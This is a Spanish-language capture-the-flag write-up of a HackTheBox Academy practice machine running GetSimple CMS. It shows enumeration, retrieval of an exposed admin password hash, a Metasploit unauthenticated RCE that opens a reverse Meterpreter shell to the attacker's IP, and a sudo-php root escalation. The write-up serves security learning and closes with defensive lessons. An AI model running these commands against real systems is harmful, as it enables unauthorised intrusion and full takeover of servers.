# HackTheBox Academy - Máquina final "Getting Started" (GetSimple CMS)

- **Dificultad:** Fácil (Skills Assessment del módulo Getting Started)
- **Sistema operativo:** Linux (Ubuntu)
- **Resumen:** CMS GetSimple vulnerable a RCE → acceso como www-data → escalada a root por sudo mal configurado sobre php.

> Máquina de prácticas de HTB Academy. No incluyo las flags.

---

## 1. Reconocimiento con Nmap

Escaneo de puertos y versiones:

```bash
nmap -Pn -sV --top-ports 100 <IP>
```

Resultado: dos puertos abiertos.

```
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.41 (Ubuntu)
```

El SSH está parcheado y sin credenciales, así que la vía de entrada es la
**web del puerto 80**.

## 2. Reconocimiento web

Identifico la aplicación con whatweb:

```bash
whatweb http://<IP>
```

El título revela el CMS: **GetSimple**. Enumero directorios con gobuster:

```bash
gobuster dir -u http://<IP>/ -w /usr/share/seclists/Discovery/Web-Content/common.txt
```

Aparecen carpetas interesantes: `/admin/`, `/data/`, `/backups/`, `/plugins/`.

## 3. Fuga de credenciales en /data/

GetSimple es un CMS **flat-file** (guarda datos en XML, no en base de datos),
así que no tiene sentido probar inyección SQL. En su lugar, el directory
listing está habilitado y puedo fisgar `/data/`.

En `/data/users/` encuentro el XML del usuario admin:

```bash
curl -s http://<IP>/data/users/admin.xml | xmllint --format -
```

```xml
<USR>admin</USR>
<PWD>d033e22ae348aeb5660fc2140aec35850c4da997</PWD>
```

Un usuario (`admin`) y un hash de contraseña.

## 4. El hash

Lo identifico como **SHA-1** con `hashid`. Es un hash muy conocido,
correspondiente a una contraseña trivial (crackeable al instante con
crackstation o hashcat `-m 100` + rockyou). Útil tenerlo, aunque al final
el exploit resultó no necesitarlo.

## 5. Acceso inicial (RCE con Metasploit)

Busco exploits para GetSimple:

```bash
searchsploit getsimple
```

Hay un RCE **no autenticado** disponible como módulo de Metasploit. Lo uso:

```
msfconsole
use exploit/multi/http/getsimplecms_unauth_code_exec
set RHOSTS <IP>
set LHOST <mi IP tun0>
run
```

Obtengo una sesión **Meterpreter** como el usuario **www-data**. Paso a una
shell normal y la mejoro:

```bash
shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

## 6. Escalada de privilegios (sudo + php)

Compruebo mis privilegios sudo:

```bash
sudo -l
```

```
(ALL : ALL) NOPASSWD: /usr/bin/php
```

www-data puede ejecutar **php como root sin contraseña**. Como PHP puede
ejecutar comandos del sistema, abuso de ello (técnica de GTFOBins) para
abrir una shell de root:

```bash
sudo php -r "system('/bin/bash');"
```

```bash
id
# uid=0(root) gid=0(root) groups=0(root)
```

**Root conseguido.** Desde aquí leo las flags de usuario y de root.

## 7. Lecciones aprendidas

- **Identificar la tecnología antes de atacar:** saber que GetSimple es
  flat-file me ahorró perder el tiempo con inyección SQL.
- **El directory listing habilitado** expuso los datos de usuarios: una mala
  configuración muy común.
- **Nunca dar sudo sobre un intérprete** (php, python, perl...): es una vía
  directa a root. GTFOBins documenta cómo se abusa de cada binario.
- La enumeración es iterativa: puerto → app → versión → exploit → acceso →
  escalada.

---

*Writeup hecho como parte de mi aprendizaje en ciberseguridad. Primera
máquina resuelta en solitario, sin guía.*
